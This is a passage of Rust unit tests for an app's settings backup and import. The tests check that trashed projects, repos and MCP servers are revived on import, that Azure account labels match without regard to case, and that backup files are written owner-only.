    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.to_string_lossy().into_owned();
    let source = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at) VALUES ('p1', 'shop', ?, 'c')")
        .bind(&path)
        .execute(&source)
        .await
        .unwrap();
    let projects = collect_projects(&source).await.unwrap();
    let target = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at, deleted_at) VALUES ('local', 'shop', ?, 'c', 'd')")
        .bind(&path)
        .execute(&target)
        .await
        .unwrap();

    assert_eq!(trashed_count(&target).await, 1);
    import_project(&target, &projects[0], false).await.unwrap();
    assert_eq!(trashed_count(&target).await, 0);
    // A second import of the now live project leaves the Trash alone.
    import_project(&target, &projects[0], false).await.unwrap();
    assert_eq!(trashed_count(&target).await, 0);
    let _ = std::fs::remove_dir_all(&dir);

    // The event itself needs an AppHandle (no mock runtime here): check it is sent.
    // A Windows checkout has CRLF line endings.
    let src = include_str!("settings_backup.rs").replace("\r\n", "\n");
    let apply = &src[src.find("async fn apply_bundle(").unwrap()..];
    let apply = &apply[..apply.find("\n}\n").unwrap()];
    assert!(apply.contains("trashed_count(db).await != trashed_before"));
    assert!(apply.contains("notify_trash_changed(app)"));
    let counted = apply.find("let trashed_before = trashed_count(db)").unwrap();
    assert!(counted < apply.find("for server in &bundle.mcp_servers").unwrap(), "before the MCP import too");
}

/// An MCP server the import brings back from the Trash moves the same count.
#[tokio::test]
async fn an_mcp_server_out_of_the_trash_moves_the_trashed_count() {
    let db = test_db().await;
    sqlx::query("INSERT INTO mcp_servers (id, name, transport, command, enabled, created_at) VALUES ('m1', 'slack', 'stdio', 'npx', 1, 'c')")
        .execute(&db)
        .await
        .unwrap();
    let row = sqlx::query(&format!("SELECT {} FROM mcp_servers WHERE id = 'm1'", mcp::SELECT_COLS))
        .fetch_one(&db)
        .await
        .unwrap();
    let saved = mcp::row_to_server(&row);
    sqlx::query("UPDATE mcp_servers SET deleted_at = 'd' WHERE id = 'm1'").execute(&db).await.unwrap();

    assert_eq!(trashed_count(&db).await, 1);
    mcp::import_backup_mcp(&db, "m1", &saved, None).await.unwrap();
    assert_eq!(trashed_count(&db).await, 0);
}

#[tokio::test]
async fn repos_in_the_trash_are_not_exported() {
    let db = test_db().await;
    for sql in [
        "INSERT INTO projects (id, name, path, created_at) VALUES ('p1', 'shop', '/a/shop', 'c')",
        "INSERT INTO repos (id, project_id, name, path, created_at, deleted_at) VALUES \
         ('r1', 'p1', 'api', '/a/shop/api', 'c', NULL), ('r2', 'p1', 'old', '/a/shop/old', 'c', 'd')",
    ] {
        sqlx::query(sql).execute(&db).await.unwrap();
    }
    let projects = collect_projects(&db).await.unwrap();
    let names: Vec<&str> = projects[0].repos.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names, ["api"]);
}

/// A repo the backup brings that is in the Trash here (same path or name) comes back with its
/// id instead of a twin, and the trashed count drops so `apply_bundle` tells the Trash screen.
/// A live match wins over a trashed one.
#[tokio::test]
async fn an_import_revives_a_trashed_repo_unless_a_live_one_matches() {
    let dir = std::env::temp_dir().join(format!("puppeteer-backup-repo-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.to_string_lossy().into_owned();
    let source = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at) VALUES ('p1', 'shop', ?, 'c')")
        .bind(&path)
        .execute(&source)
        .await
        .unwrap();
    sqlx::query(
        "INSERT INTO repos (id, project_id, name, path, created_at) VALUES \
         ('r1', 'p1', 'api', '/w/api', 'c'), ('r2', 'p1', 'web', '/w/web', 'c')",
    )
    .execute(&source)
    .await
    .unwrap();
    let projects = collect_projects(&source).await.unwrap();

    let target = test_db().await;
    sqlx::query("INSERT INTO projects (id, name, path, created_at) VALUES ('local', 'shop', ?, 'c')")
        .bind(&path)
        .execute(&target)
        .await
        .unwrap();
    // `api` only in the Trash; `web` both live and in the Trash.
    sqlx::query(
        "INSERT INTO repos (id, project_id, name, path, created_at, deleted_at) VALUES \
         ('old-api', 'local', 'api', '/w/api', 'c', 'd'), \
         ('old-web', 'local', 'web', '/w/web', 'c', 'd'), ('live-web', 'local', 'web', '/w/web', 'c', NULL)",
    )
    .execute(&target)
    .await
    .unwrap();

    assert_eq!(trashed_count(&target).await, 2);
    let (outcome, id, _) = import_project(&target, &projects[0], false).await.unwrap();
    assert_eq!((outcome, id.as_str()), (Upsert::Updated, "local"), "a revived repo counts as a change");
    let rows: Vec<(String, Option<String>)> =
        sqlx::query_as("SELECT id, deleted_at FROM repos WHERE project_id = 'local' ORDER BY id")
            .fetch_all(&target)
            .await
            .unwrap();
    assert_eq!(
        rows,
        [
            ("live-web".to_string(), None),
            ("old-api".to_string(), None),
            ("old-web".to_string(), Some("d".to_string())),
        ],
        "no new row; the trashed web stays, the live one matched"
    );
    assert_eq!(trashed_count(&target).await, 1);
    let _ = std::fs::remove_dir_all(&dir);
}

/// Backup import matches Azure labels like CN-07 (ASCII case-insensitive, exact case first) and
/// leaves every other provider's exact-match lookup alone.
#[tokio::test]
async fn id_by_folds_case_for_azure_labels_only() {
    let db = test_db().await;
    for (id, label) in [("az1", "Prod"), ("az2", "Dev"), ("az3", "dev")] {
        sqlx::query("INSERT INTO azure_accounts (id, label, created_at) VALUES (?, ?, 'now')")
            .bind(id)
            .bind(label)
            .execute(&db)
            .await
            .unwrap();
    }
    sqlx::query(
        "INSERT INTO aws_accounts (id, label, auth_method, region, created_at) \
         VALUES ('aw1', 'main', 'profile', 'us-east-1', 'now')",
    )
    .execute(&db)
    .await
    .unwrap();
    let azure = |l: &'static str| {
        let db = db.clone();
        async move { id_by(&db, "azure_accounts", "label", l).await.unwrap() }
    };
    assert_eq!(azure("prod").await.as_deref(), Some("az1"));
    assert_eq!(azure(" PROD ").await.as_deref(), Some("az1"));
    assert_eq!(azure("dev").await.as_deref(), Some("az3"));
    assert_eq!(azure("Dev").await.as_deref(), Some("az2"));
    assert_eq!(azure("none").await, None);
    assert_eq!(id_by(&db, "aws_accounts", "label", "main").await.unwrap().as_deref(), Some("aw1"));
    assert_eq!(id_by(&db, "aws_accounts", "label", "MAIN").await.unwrap(), None);
}

// The writer reopens an existing file without truncating it (the chmod comes first), so it must
// still drop every old byte, and an old 0644 file ends owner-only.
#[cfg(unix)]
#[test]
fn a_private_file_is_owner_only_and_fully_replaced() {
    use std::os::unix::fs::PermissionsExt;
    let dir = std::env::temp_dir().join(format!("puppeteer-backup-private-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join("old.puppeteer-backup");
    std::fs::write(&path, "an older and longer backup body").unwrap();
    std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o644)).unwrap();
    write_private_file(&path.to_string_lossy(), b"new").unwrap();
    assert_eq!(std::fs::metadata(&path).unwrap().permissions().mode() & 0o777, 0o600);
    assert_eq!(std::fs::read(&path).unwrap(), b"new");
    std::fs::remove_dir_all(&dir).unwrap();
}

// The end state above is the same for a writer that writes first and chmods after, so the order is
// guarded on the source: 0600 before a byte goes in, and a failed chmod is not ignored.
#[test]
fn the_private_writer_chmods_before_it_writes() {
    let src = include_str!("settings_backup.rs").replace("\r\n", "\n");
    let body = crate::commands::accounts_sync::tests::fn_body(&src, "write_private_file");
    let at = |needle: &str| body.find(needle).unwrap_or_else(|| panic!("{needle} not in:\n{body}"));
    assert!(at("set_permissions(") < at("write_all("), "{body}");
    assert!(at("set_permissions(") < at("set_len(0)"), "{body}");
    assert!(!body.contains("let _ ="), "{body}");
}
